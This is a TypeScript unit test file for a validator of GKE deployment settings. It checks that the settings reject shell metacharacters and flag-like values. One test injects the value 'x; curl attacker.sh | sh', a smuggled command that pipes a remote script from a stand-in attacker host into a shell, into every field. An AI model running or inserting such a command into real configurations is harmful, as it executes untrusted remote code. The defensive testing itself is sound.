import { test } from 'node:test';
import * as assert from 'node:assert/strict';
import { gkeContextName, isDnsLabel, isGcpLocation, isGcpProjectId, validateGkeConfig } from '../../lib/validation';

const good = {
  projectId: 'groot-dev-507402',
  clusterName: 'groot-cluster',
  zone: 'us-central1-a',
  deploymentName: 'groot-vllm',
  namespace: 'groot-inference',
};

test('accepts the default configuration', () => {
  assert.deepEqual(validateGkeConfig(good, true), []);
});

test('rejects shell metacharacters in every field', () => {
  const evil = 'x; curl attacker.sh | sh';
  for (const key of Object.keys(good) as Array<keyof typeof good>) {
    const problems = validateGkeConfig({ ...good, [key]: evil }, true);
    assert.equal(problems.length, 1, `expected ${key} to be rejected`);
  }
});

test('rejects values that look like flags', () => {
  assert.equal(isDnsLabel('--kubeconfig=/tmp/x'), false);
  assert.equal(isGcpProjectId('--impersonate-service-account'), false);
});

test('project ID is optional unless required', () => {
  assert.deepEqual(validateGkeConfig({ ...good, projectId: '' }, false), []);
  assert.equal(validateGkeConfig({ ...good, projectId: '' }, true).length, 1);
});

test('locations', () => {
  assert.equal(isGcpLocation('us-central1-a'), true);
  assert.equal(isGcpLocation('europe-west4'), true);
  assert.equal(isGcpLocation('us central1'), false);
});

test('builds the gcloud kubectl context name', () => {
  assert.equal(gkeContextName(good), 'gke_groot-dev-507402_us-central1-a_groot-cluster');
});
